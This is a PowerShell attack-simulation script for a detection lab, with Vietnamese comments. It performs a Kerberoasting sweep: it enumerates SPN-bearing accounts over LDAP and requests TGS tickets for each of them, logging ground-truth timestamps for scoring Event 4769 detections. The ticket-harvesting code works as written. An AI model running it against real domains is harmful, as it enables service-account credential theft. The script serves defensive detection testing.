<#
.SYNOPSIS
    attack_kerberoast_sweep_multi_spn.ps1
    Kich ban 2D (sweep): Kerberoasting quet nhieu SPN - 1 tai khoan bi chiem (vi du BS_BacSi001) xin ve TGS
    cho tat ca tai khoan dich vu co SPN trong mien, trong mot cua so ngan.
.NOTES
    Lab co lap. MITRE: T1558.003.
    Mot client xin nhieu SPN trong mot cua so la tin hieu cua SC2-V3; HIS hop le chi xin 1 SPN.
    Dich: SVC_PACS_Imaging, SVC_HIS_Report, SVC_Backup_SQL, SVC_HIS_Database. Khong gom SVC_LIS_Lab (ly do: README.md cung thu muc).
    Moi SPN sinh 1 Event 4769 tren DC01 (ServiceName = tai khoan dich vu, TargetUserName = client dang xin).
#>

param(
    # Nen truyen tay. Khong truyen thi script quet SPN qua LDAP: sinh them 1644 ngoai cua so SC1 (thanh FP gia cua SC1-V4)
    #   va ket qua co ca krbtgt.
    [string[]]$Spns = @()
)

$ErrorActionPreference = "SilentlyContinue"

$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }

# 1. Liet ke SPN: tim moi tai khoan user co SPN.
if (-not $Spns -or $Spns.Count -eq 0) {
    $searcher = [adsisearcher]"(&(objectCategory=user)(servicePrincipalName=*))"
    $searcher.PageSize = 200
    $null = $searcher.PropertiesToLoad.Add("serviceprincipalname")
    $found = @()
    foreach ($r in $searcher.FindAll()) {
        foreach ($spn in $r.Properties["serviceprincipalname"]) { $found += [string]$spn }
    }
    $Spns = $found | Sort-Object -Unique
}

if (-not $Spns -or $Spns.Count -eq 0) {
    Write-Warning "Khong tim duoc SPN nao. Kiem quyen doc LDAP, hoac truyen tay -Spns. Khong xin ve."
    return
}

$start = Get-Date   # chi ghi vao file khi da xin du ve
Write-Host "[*] [SC2-2D SWEEP] Kerberoast quet $($Spns.Count) SPN tu tai khoan hien tai." -ForegroundColor Cyan
Write-Host "    bat dau: $(Get-Date -Format 'o')" -ForegroundColor Yellow

Add-Type -AssemblyName System.IdentityModel
klist purge | Out-Null   # xoa ve cu de moi SPN deu sinh TGS-REQ moi (4769)
$failed = @()
foreach ($spn in $Spns) {
    try {
        $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn
        Write-Host "    + Xin ve TGS cho $spn" -ForegroundColor Gray
    } catch {
        $failed += $spn
        Write-Host "    - Khong xin duoc ve cho $spn" -ForegroundColor Red
    }
    Start-Sleep -Milliseconds 300   # giu nhip, van nam gon trong 1 cua so V3
}

$end = Get-Date
if ($failed) {
    throw "Khong xin duoc ve cho $($failed.Count)/$($Spns.Count) SPN ($($failed -join ', ')), khong ghi ground truth. Sua SPN, reset (guide muc 7.4) roi thu lai."
}
"$($start.ToString('o')),SC2-2D,START" | Add-Content -Path $GtFile
"$($end.ToString('o')),SC2-2D,END"     | Add-Content -Path $GtFile
Write-Host "    ket thuc: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2D] Xong. DC01 -> Security -> nhieu Event 4769 cung TargetUserName, ServiceName khac nhau (= sweep)." -ForegroundColor Green
